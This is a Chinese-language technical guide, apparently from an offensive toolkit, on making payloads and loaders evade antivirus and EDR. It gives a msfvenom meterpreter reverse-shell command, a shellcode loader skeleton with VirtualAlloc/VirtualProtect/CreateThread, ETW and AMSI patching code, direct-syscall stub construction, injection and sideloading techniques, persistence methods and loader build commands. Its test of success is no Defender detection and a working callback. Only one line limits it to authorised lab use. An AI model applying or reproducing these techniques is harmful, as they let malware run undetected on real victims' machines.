# 免杀与规避（Evasion / Loader / Shellcode 编码）

目标：让 payload/loader 在目标环境落地运行且不触发静态/动态检测。分静态（文件特征、导入表、字符串、签名）与动态（行为、ETW/AMSI、EDR hook）。

## 1. 静态层

- **字符串**：敏感字符串 XOR 0x5A/RC4 加密，运行时解密；不用宽字符明文；
- **导入表**：少直接导入 `VirtualAlloc` 等敏感 API → 用 `GetProcAddress` 动态解析（从 `kernel32`/`ntdll` 导出表哈希查找）；
- **节区**：新节随机名/伪造 `.rdata`；可 RW→RX 分步（`VirtualProtect` 翻转）；加密 stub；
- **签名 / 资源**：带合法数字签名（签名窃取/滥用）、图标/版本信息与外壳程序一致；
- **体积/熵**：避免高熵整段（会被判 packer）；分段加密。

## 2. shellcode 编码/分离

- 生成：`msfvenom -p windows/x64/meterpreter/reverse_https LHOST=... LPORT=443 -f c -e x64/xor_dynamic -i 3`；
- 编码器：XOR/RC4/AES（stub 解密后 `VirtualAlloc`→ 写→ `VirtualProtect`→ `CreateThread`）；
- 分离：shellcode 存远端（HTTP/DNS）或资源段，loader 拉取后解密执行；
- 分片：shellcode 分成 4 chunk，跨多次 `VirtualAllocEx`+`WriteProcessMemory` 写入。

## 3. 执行方式（loader 骨架）

```c
// 伪代码骨架（真实工程用 ntdll 直调/哈希解析）
LPVOID p = VirtualAlloc(NULL, sz, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
memcpy(p, payload, sz);
VirtualProtect(p, sz, PAGE_EXECUTE_READ, &old);
CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)p, NULL, 0, NULL);
```

- 进阶：`NtCreateSection(SEC_IMAGE)` + `NtMapViewOfSection` 映射到目标进程；`QueueUserAPC`/`NtCreateThreadEx`；
- **白加黑**：用已签名合法程序（带 DLL 搜索顺序缺陷）侧加载恶意 DLL（同目录、同名导出函数）；
- **进程注入**：`CreateRemoteThread`、`NtCreateThreadEx`、APC 注入、线程劫持、`SetThreadContext`；
- **睡眠混淆**：`EKKO`（`RtlCreateTimer`/`RtlAddFunctionTable`）、回调 `CreateTimerQueueTimer`；Flock/Foliage 加密内存；
- **调用栈伪造**：伪造返回地址到 `ntdll!RtlUserThreadStart` 等合法栈帧。

## 4. 动态检测对抗

- **ETW**：`ntdll!EtwEventWrite` 首字节改 `0xC3`（ret）；`EtwEventWriteFull`；AMSI：`AmsiScanBuffer` 改返回 `AMSI_RESULT_CLEAN`；
- **AMSI**：patch `amsi.dll!AmsiScanBuffer` → `mov eax, 0x80070057`；或 `AmsiOpenSession`；
- **ntdll unhook / 直接系统调用**：按 SSN 写 stub；`Perun's Fart` / `SysWhispers2/3`；
- **反调试**：`PEB->BeingDebugged`、`NtQueryInformationProcess`、硬件断点寄存器清 0；
- **反 VM**：CPUID hypervisor 位、MAC/注册表/进程/服务枚举；
- **反沙箱**：延时执行、检查内存/CPU/文件名/用户交互；
- **进程/模块隐藏**：unlink PEB LDR list（注意稳定性）。

## 5. 持久化（按权限选择）

- HKCU/HKLM Run 键；`schtasks /create /sc onlogon`；
- 服务启动（管理员）；WMI 事件订阅；COM 劫持；`AppInit_DLLs`（已弃用）；
- 计划任务 + 隐藏窗口；启动文件夹；`Winlogon Shell`。

## 6. 验证与判据

- 静态：`Defender` 扫描无检出；`strings` 无敏感明文；导入表无高危 API（或只用 LoadLibrary/GetProcAddress）；
- 动态：EDR 日志无告警；`Get-MpThreatDetection` 空；运行后功能成功（如回连/弹窗）；
- 回滚：每次改动留 patch 记录，可恢复原文件。

## 7. 注意

- 只在授权/实验环境做；本地测试前做好快照或杀软排除。


## 8. 完整 C++ loader 模板（evasion_loader.cpp）

项目内置 `templates/evasion_loader.cpp`，由 `node tools/attacks/evasion_loader.mjs --out loader.cpp --key 0x5A` 生成。核心：
- `XOR 0x5A` 解密 `unsigned char payload[]`；
- 动态解析 `VirtualAlloc/VirtualProtect/CreateThread`（`GetProcAddress`），不直接导入敏感 API；
- `VirtualAlloc(NULL, sz, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` → 拷贝 → `VirtualProtect(PAGE_EXECUTE_READ)` → `CreateThread`；
- 可选 `patchETW`: 将 `ntdll!EtwEventWrite` 首字节写 `0xC3`（ret）；`patchAMSI`: `amsi.dll!AmsiScanBuffer` 首字节写 `0xC3`（模块未加载则跳过）；
- 构建：`cl /O2 /MT /EHsc loader.cpp /Fe:loader.exe` 或 `x86_64-w64-mingw32-g++ -O2 -static -o loader.exe loader.cpp`。

关键系统调用（x64）：`NtAllocateVirtualMemory` SSN 取法：从 `ntdll!NtAllocateVirtualMemory` 前 4 字节 `4C 8B D1 B8 <SSN>` 读 SSN，再写 `mov r10,rcx; mov eax,ssn; syscall; ret` stub。ETW 地址：`GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "EtwEventWrite")`，`VirtualProtect(p,1,PAGE_EXECUTE_READWRITE,&old); *(BYTE*)p=0xC3;`。
